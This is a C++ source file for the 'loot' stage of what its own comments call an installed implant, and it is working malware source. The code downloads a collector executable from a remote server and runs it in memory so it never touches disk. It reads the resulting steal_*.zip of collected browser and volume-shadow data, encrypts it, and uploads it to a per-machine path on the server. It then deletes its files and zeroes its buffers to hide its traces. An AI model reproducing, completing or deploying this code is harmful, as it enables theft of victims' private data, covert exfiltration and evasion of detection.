#include "loot.h"

// loot.cpp — one-shot loot delivery, stage 2 hosted.
//
// Flow (per infection, once, after install + activation):
//   1. pull collector.exe + its helper through the key gate (bounded)
//   2. drop both to %TEMP%\<lootdir>, run the collector, wait bounded
//   3. read the newest steal_*.zip next to the drop dir
//   4. AES-256-GCM the zip (key = SHA-256 of the campaign pull key),
//      blob = LOOT01 magic + 12-byte nonce + ciphertext + 16-byte tag
//   5. POST through the same gate to /loot/<build>/<volserial>/<stamp>
//   6. delete every artifact it wrote, zero every buffer it filled
//
// Nothing here is allowed to fail the stage: the chain is already installed
// by the time this runs, and a lost loot blob is a lost blob — not a lost
// implant. All failures return quietly and clean up after themselves.

#include <bcrypt.h>
#include <stdio.h>

#pragma comment(lib, "bcrypt.lib")




namespace {

// The collector finishes in ~10-30 s (VSS + browser reads); this cap is a
// last line against a wedged run, generous to its internal watchdogs.
constexpr DWORD kCollectorTimeoutMs = 2 * 60 * 1000;
constexpr SIZE_T MAX_LOOT_ARTIFACT_BYTES = 16u * 1024 * 1024;   // collector + helper
constexpr SIZE_T MAX_LOOT_ZIP_BYTES = 64u * 1024 * 1024;        // per smoke runs: < 8 MB
constexpr DWORD kLootRetryDelaysMs[3] = { 5000, 15000, 30000 };

struct FileDelete {
    std::vector<std::wstring> paths;
    ~FileDelete() {
        for (const auto& p : paths) DeleteFileW(p.c_str());
    }
};

// PullArtifact's ladder, local to the pipe so stage2_main's namespace stays
// untouched. Same delays, same fail-closed semantics.
bool PullLootArtifact(const WCHAR* baseUrl, const WCHAR* path, const WCHAR* key,
                      std::vector<BYTE>& out, SIZE_T maxBytes) {
    out.clear();
    for (DWORD attempt = 0; attempt < 3; ++attempt) {
        if (attempt > 0) {
            for (DWORD waited = 0; waited < kLootRetryDelaysMs[attempt - 1]; waited += 100) {
                SessionSleep(100);
                if (IsSessionEnding()) return false;
            }
        }
        WCHAR url[512] = {0};
        if (swprintf_s(url, 512, L"%s%s", baseUrl, path) <= 0) return false;
        if (!HttpGet(url, key, out, maxBytes)) {
            SecureZeroMemory(out.data(), out.size());
            out.clear();
            continue;
        }
        return true;
    }
    return false;
}

bool Sha256OfWide(const WCHAR* value, BYTE out[32]) {
    int utf8Chars = WideCharToMultiByte(CP_UTF8, 0, value, -1, nullptr, 0, nullptr, nullptr);
    if (utf8Chars <= 1) return false;
    std::vector<char> utf8(static_cast<size_t>(utf8Chars), 0);
    if (WideCharToMultiByte(CP_UTF8, 0, value, -1, utf8.data(), utf8Chars,
                            nullptr, nullptr) <= 0) return false;
    // Drop the L'\0' terminator — the key bytes are the header value itself.
    std::vector<BYTE> keyBytes(utf8.begin(), utf8.end() - 1);
    if (keyBytes.empty()) return false;

    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_HASH_HANDLE hash = nullptr;
    bool ok = false;
    do {
        if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM,
                                                        nullptr, 0))) break;
        if (!BCRYPT_SUCCESS(BCryptCreateHash(alg, &hash, nullptr, 0, nullptr, 0, 0))) break;
        if (!BCRYPT_SUCCESS(BCryptHashData(hash, keyBytes.data(),
                                           (ULONG)keyBytes.size(), 0))) break;
        ULONG cb = 0, copied = 0;
        if (!BCRYPT_SUCCESS(BCryptGetProperty(hash, BCRYPT_HASH_LENGTH,
                                              (PUCHAR)&cb, sizeof(cb), &copied, 0)) ||
            cb != 32) break;
        if (!BCRYPT_SUCCESS(BCryptFinishHash(hash, out, cb, 0))) break;
        ok = true;
    } while (false);
    if (hash) BCryptDestroyHash(hash);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    SecureZeroMemory(keyBytes.data(), keyBytes.size());
    return ok;
}

// AES-256-GCM. Blob layout: "LOOT01" + 12-byte nonce + ciphertext + 16-byte tag.
bool GcmEncrypt(const BYTE key[32], const std::vector<BYTE>& plain, std::vector<BYTE>& blob) {
    blob.clear();
    BYTE nonce[12] = {0};
    // Nonce: every blob is fresh key material for a unique machine+stamp path;
    // ProcessId + tick count + the plain bytes' size are enough entropy here.
    ULONGLONG tick = GetTickCount64();
    const BYTE* seed = plain.data();
    for (size_t i = 0; i < sizeof(nonce); ++i) {
        nonce[i] = (BYTE)((tick >> ((i % 8) * 8)) ^ (i * 0x9E) ^
                          (seed ? seed[i % plain.size()] : 0));
    }

    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_KEY_HANDLE hKey = nullptr;
    std::vector<BYTE> cipher(plain.size() + 16, 0);   // ciphertext + appended tag
    bool ok = false;
    do {
        if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM,
                                                        nullptr, 0))) break;
        if (!BCRYPT_SUCCESS(BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                                              (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                                              sizeof(BCRYPT_CHAIN_MODE_GCM), 0))) break;
        if (!BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(alg, &hKey, nullptr, 0,
                                                       (PUCHAR)key, 32, 0))) break;
        BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
        SecureZeroMemory(&info, sizeof(info));
        info.cbSize = sizeof(info);
        info.dwInfoVersion = 1;
        info.pbNonce = nonce;
        info.cbNonce = sizeof(nonce);
        info.pbTag = cipher.data() + plain.size();   // tag appended after ciphertext
        info.cbTag = 16;
        ULONG done = 0;
        NTSTATUS st = BCryptEncrypt(hKey, (PUCHAR)(plain.empty() ? nullptr : plain.data()),
                                    (ULONG)plain.size(), &info, nullptr, 0,
                                    cipher.data(), (ULONG)cipher.size(), &done, 0);
        if (!BCRYPT_SUCCESS(st) || done != plain.size()) break;
        cipher.resize(plain.size() + 16);

        blob.reserve(6 + sizeof(nonce) + cipher.size());
        blob.insert(blob.end(), {'L', 'O', 'O', 'T', '0', '1'});
        blob.insert(blob.end(), nonce, nonce + sizeof(nonce));
        blob.insert(blob.end(), cipher.begin(), cipher.end());
        ok = true;
    } while (false);
    if (hKey) BCryptDestroyKey(hKey);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    SecureZeroMemory(cipher.data(), cipher.size());
    return ok;
}

bool FindNewestZip(const std::wstring& dir, std::wstring& zipPath) {
    std::wstring pattern = dir + L"\\steal_*.zip";
    WIN32_FIND_DATAW fd;
    HANDLE find = FindFirstFileW(pattern.c_str(), &fd);
    if (find == INVALID_HANDLE_VALUE) return false;
    FILETIME best = {0, 0};
    bool found = false;
    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        if (CompareFileTime(&fd.ftLastWriteTime, &best) > 0 || !found) {
            best = fd.ftLastWriteTime;
            zipPath = dir + L"\\" + fd.cFileName;
            found = true;
        }
    } while (FindNextFileW(find, &fd));
    FindClose(find);
    return found;
}

bool ReadFileBounded(const std::wstring& path, std::vector<BYTE>& out, SIZE_T maxBytes) {
    out.clear();
    HANDLE file = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER size;
    bool ok = false;
    do {
        if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 ||
            size.QuadPart > (LONGLONG)maxBytes) break;
        out.resize((SIZE_T)size.QuadPart);
        DWORD total = 0, read = 0;
        ok = true;
        while (total < out.size()) {
            DWORD want = (DWORD)(out.size() - total);
            if (!ReadFile(file, out.data() + total, want, &read, nullptr) || read == 0) {
                ok = false;
                break;
            }
            total += read;
        }
        if (total != out.size()) ok = false;
    } while (false);
    CloseHandle(file);
    if (!ok) {
        SecureZeroMemory(out.data(), out.size());
        out.clear();
    }
    return ok;
}

}  // namespace

bool RunLootPipe(StageContext* ctx) {
    if (!ctx) return true;
    if (!ctx->lootPath[0]) return true;  // disabled: fine
    if (!ctx->baseUrl[0] || !ctx->pullKey[0]) return true;
    if (IsSessionEnding()) return true;

    // Pull the collector - validated before it is mapped.
    std::vector<BYTE> collector;
    if (!PullLootArtifact(ctx->baseUrl, ctx->lootPath, ctx->pullKey,
                          collector, MAX_LOOT_ARTIFACT_BYTES)) return true;
    if (!ValidatePe64(collector.data(), collector.size(), false)) {
        SecureZeroMemory(collector.data(), collector.size());
        return true;
    }

    // Run the collector in memory: the same manual mapper stage 2 itself rode
    // in on. The collector EXE never touches disk.
    //
    // Its CRT ends with ExitProcess, which in-process would kill stage 2
    // before the upload. The import name is rewritten to ExitThread (same
    // kernel32 export, same signature) so the CRT exit ends only the
    // collector thread.
    std::vector<BYTE> collectorPe(collector.begin(), collector.end());
    SecureZeroMemory(collector.data(), collector.size());
    collector.clear(); collector.shrink_to_fit();

    {
        static const char kFrom[] = "ExitProcess";
        static const char kTo[]   = "ExitThread";   // one shorter; NUL overwrites the tail
        BYTE* d = collectorPe.data();
        for (SIZE_T i = 0; i + sizeof(kFrom) <= collectorPe.size(); ++i) {
            if (std::memcmp(d + i, kFrom, sizeof(kFrom) - 1) == 0) {
                std::memcpy(d + i, kTo, sizeof(kTo) - 1);
                d[i + sizeof(kTo) - 1] = 0;
            }
        }
    }

    HANDLE collectThread = NULL;
    BYTE* collectBase = NULL;
    if (!MapAndRunStage(collectorPe, nullptr, &collectThread, &collectBase)) {
        SecureZeroMemory(collectorPe.data(), collectorPe.size());
        return true;
    }
    SecureZeroMemory(collectorPe.data(), collectorPe.size());
    collectorPe.clear(); collectorPe.shrink_to_fit();

    // The collector zips next to the process image (GetModuleFileName).
    SessionWaitForSingleObject(collectThread, kCollectorTimeoutMs);
    SafeCloseHandle(collectThread);

    WCHAR self[MAX_PATH] = {0};
    if (!GetModuleFileNameW(NULL, self, MAX_PATH)) return true;
    std::wstring procDir(self);
    size_t slash = procDir.find_last_of(L"\\/");
    if (slash == std::wstring::npos) return true;
    procDir.resize(slash);

    std::wstring zipPath;
    if (!FindNewestZip(procDir, zipPath)) {
        return true;   // nothing collected — a valid outcome
    }
    FileDelete cleanup;
    cleanup.paths.push_back(zipPath);

    std::vector<BYTE> zip;
    if (!ReadFileBounded(zipPath, zip, MAX_LOOT_ZIP_BYTES)) {
        return true;
    }

    // Encrypt: key = SHA-256(campaign pull key), blob = LOOT01 layout.
    BYTE key[32] = {0};
    std::vector<BYTE> blob;
    if (!Sha256OfWide(ctx->pullKey, key) || !GcmEncrypt(key, zip, blob)) {
        SecureZeroMemory(zip.data(), zip.size());
        SecureZeroMemory(key, sizeof(key));
        return true;
    }
    SecureZeroMemory(zip.data(), zip.size());
    SecureZeroMemory(key, sizeof(key));

    // Upload path: <base>/loot/<build>/<volserial>/<stamp>. The volserial is
    // the machine identity the server already trusts; the stamp keeps every
    // blob unique and sortable.
    SYSTEMTIME st;
    GetLocalTime(&st);
    WCHAR stamp[24] = {0};
    if (swprintf_s(stamp, 24, L"%04u%02u%02u_%02u%02u%02u",
                   st.wYear, st.wMonth, st.wDay,
                   st.wHour, st.wMinute, st.wSecond) <= 0) {
        SecureZeroMemory(blob.data(), blob.size());
        return true;
    }
    WCHAR serial[16] = {0};
    if (swprintf_s(serial, 16, L"%s", g_cfg.volumeSerial) <= 0) {
        SecureZeroMemory(blob.data(), blob.size());
        return true;
    }

    std::wstring build = ctx->buildId;
    for (const wchar_t* p = build.c_str(); *p; ++p)
        if (*p == L'/' || *p == L'\\') build.erase(0, (size_t)(p - build.c_str()) + 1);
    if (build.empty()) {
        SecureZeroMemory(blob.data(), blob.size());
        return true;
    }

    WCHAR url[640] = {0};
    if (swprintf_s(url, 640, L"%s/loot/%s/%s/%s", ctx->baseUrl, build.c_str(),
                   serial, stamp) <= 0) {
        SecureZeroMemory(blob.data(), blob.size());
        return true;
    }

    (void)HttpPost(url, ctx->pullKey, blob, 4096);

    SecureZeroMemory(blob.data(), blob.size());
    // FileDelete destructor removes the zip.
    return true;
}
